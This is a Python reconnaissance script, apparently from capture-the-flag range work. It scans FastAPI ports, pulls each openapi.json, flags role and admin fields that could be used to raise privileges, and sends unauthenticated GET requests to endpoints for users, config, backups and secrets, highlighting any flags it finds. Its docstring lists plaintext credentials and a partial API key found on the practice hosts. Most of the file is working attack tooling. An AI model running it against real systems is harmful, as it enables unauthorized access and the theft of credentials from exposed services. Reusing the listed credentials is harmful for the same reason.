# -*- coding: utf-8 -*-
"""
fastapi_six.py — FastAPI/uvicorn 端口批量"六连"探测脚本(纯标准库, 零依赖)

来源: 2026-08-04 192.168.1.5 靶场 + 2026-08-09 172.20.10.4 靶场实战打法固化。
替代每轮手写 urllib req() 样板; 对 920x 一类 FastAPI 高位端口段一次跑完。

用法:
  python fastapi_six.py <host>                     # 默认探 9201-9206
  python fastapi_six.py <host> 9201 9202 9203      # 指定端口
  python fastapi_six.py <host> --ports 9201-9206   # 区间写法(直接传 9201-9206)
  python fastapi_six.py <host> --save out.json     # 结果落盘(JSON)

六连步骤(对每个端口):
  1. GET /openapi.json          # 一次拿全量 API + 参数 schema(最高价值)
  2. GET /docs /redoc           # 确认是 FastAPI(仅状态码, 不细看)
  3. 解析 components/schemas    # RegisterReq/LoginReq 字段(找 role/权限字段)
  4. 自动挑高价值 GET 接口未授权探测:
     user/admin/config/backup/download/export/nas/register/login/system/file/secret/key
  5. 响应摘要(前 160 字符) + flag{...} 高亮
  6. 汇总输出(每端口一行) + 可选 JSON 落盘

高价值接口实例(实战命中):
  /api/users               -> 明文密码 (9204: manager/Luyu@2026)
  /api/system/config       -> NAS/DB 凭据 (9202: admin/mengchong2025)
  /api/config              -> LLM API key (9205: sk-dem...-key)
  /api/backups             -> 备份清单 (9206: 可任意下载)
  /nas/files?username=&password= -> NAS 文件列表

注意:
  - 只做只读 GET; 写接口(register/login)不在脚本内自动打
  - Windows 无 Git Bash 环境: 用 python 直接跑即可(本脚本无 shell 依赖)
"""
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

UA = {"User-Agent": "Mozilla/5.0 fastapi_six"}

# 高价值路径关键词(自动从 openapi paths 里挑)
HIGH_KW = ("user", "admin", "config", "backup", "download", "export",
           "nas", "register", "login", "system", "file", "secret", "key")


def http_get(url, timeout=6):
    """GET 请求, 返回 (status, headers, body_bytes); 异常返回 ("ERR", {}, msg)"""
    req = urllib.request.Request(url, headers=UA)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, dict(r.headers), r.read()
    except urllib.error.HTTPError as e:
        try:
            body = e.read()
        except Exception:
            body = b""
        return e.code, dict(e.headers), body
    except Exception as e:
        return "ERR", {}, str(e).encode("utf-8", "replace")


def probe_port(host, port, check_unauth=True):
    """对单个端口跑 openapi 六连, 返回结果 dict"""
    base = "http://%s:%s" % (host, port)
    res = {"port": port, "base": base}
    st, h, b = http_get(base + "/openapi.json")
    if st != 200:
        res["openapi"] = False
        res["status"] = st
        return res
    res["openapi"] = True
    try:
        spec = json.loads(b.decode("utf-8", "replace"))
    except Exception:
        res["error"] = "openapi.json 非合法 JSON"
        return res
    info = spec.get("info", {})
    res["title"] = info.get("title", "?")
    res["version"] = info.get("version", "?")
    paths = spec.get("paths", {})
    schemas = spec.get("components", {}).get("schemas", {})
    res["path_count"] = len(paths)
    res["schema_count"] = len(schemas)
    # 高价值路径(方法标注)
    high = {}
    for p, methods in paths.items():
        pl = p.lower()
        if any(k in pl for k in HIGH_KW):
            high[p] = ",".join(m.upper() for m in methods if m in ("get", "post", "put", "delete"))
    res["high_paths"] = high
    # 注册/登录 schema 里的权限字段线索
    role_fields = []
    for sname, s in schemas.items():
        props = s.get("properties", {}) if isinstance(s, dict) else {}
        for fname in props:
            if any(k in fname.lower() for k in ("role", "permission", "is_admin", "admin")):
                role_fields.append("%s.%s" % (sname, fname))
    res["role_fields"] = role_fields
    # 未授权 GET 高价值接口直探(GET 方法且无大参数)
    if check_unauth:
        hits = {}
        for p in sorted(high):
            methods = high[p].split(",")
            if "GET" in methods and "{" not in p:
                st2, h2, b2 = http_get(base + p, timeout=5)
                if st2 == 200:
                    txt = b2[:200].decode("utf-8", "replace").replace("\n", " ")
                    hits[p] = txt
        res["unauth_hits"] = hits
    return res


def parse_ports(arg_list, default_range=(9201, 9207)):
    """解析端口参数: 支持单端口/多端口/区间 '9201-9206'"""
    ports = []
    for a in arg_list:
        if re.match(r"^\d+-\d+$", a):
            lo, hi = map(int, a.split("-"))
            ports.extend(range(lo, hi + 1))
        elif a.isdigit():
            ports.append(int(a))
    if not ports:
        lo, hi = default_range
        ports = list(range(lo, hi))
    return sorted(set(ports))


def main(argv):
    if not argv or argv[0] in ("-h", "--help"):
        print(__doc__)
        return 0
    host = argv[0]
    rest = [a for a in argv[1:] if not a.startswith("--")]
    save_path = None
    for i, a in enumerate(argv):
        if a == "--save" and i + 1 < len(argv):
            save_path = argv[i + 1]
    ports = parse_ports(rest)
    print("== FastAPI 六连: %s 端口 %s ==" % (host, ports))
    all_res = []
    for p in ports:
        r = probe_port(host, p)
        all_res.append(r)
        if not r.get("openapi"):
            print("  [%s] openapi: 非FastAPI(status=%s)" % (p, r.get("status")))
            continue
        line = "  [%s] %s v%s | paths=%d schemas=%d" % (
            p, r.get("title", "?"), r.get("version", "?"),
            r.get("path_count", 0), r.get("schema_count", 0))
        if r.get("role_fields"):
            line += " | 提权字段: %s" % ",".join(r["role_fields"])
        print(line)
        uh = r.get("unauth_hits") or {}
        if uh:
            for path, txt in uh.items():
                flag = re.search(r"flag\{[^}]+\}", txt)
                mark = " ★FLAG★ " if flag else ""
                print("      [未授权200]%s %s -> %s" % (mark, path, txt[:120]))
        else:
            print("      未授权 GET 无 200 命中")
    # flag 汇总
    flags = []
    for r in all_res:
        for txt in (r.get("unauth_hits") or {}).values():
            for m in re.findall(r"flag\{[^}]+\}", txt):
                flags.append("%s:%s" % (r.get("port"), m))
    if flags:
        print("\n== FLAG ==")
        for f in flags:
            print("  ", f)
    if save_path:
        with open(save_path, "w", encoding="utf-8") as f:
            json.dump(all_res, f, ensure_ascii=False, indent=2)
        print("\n结果已存:", save_path)
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
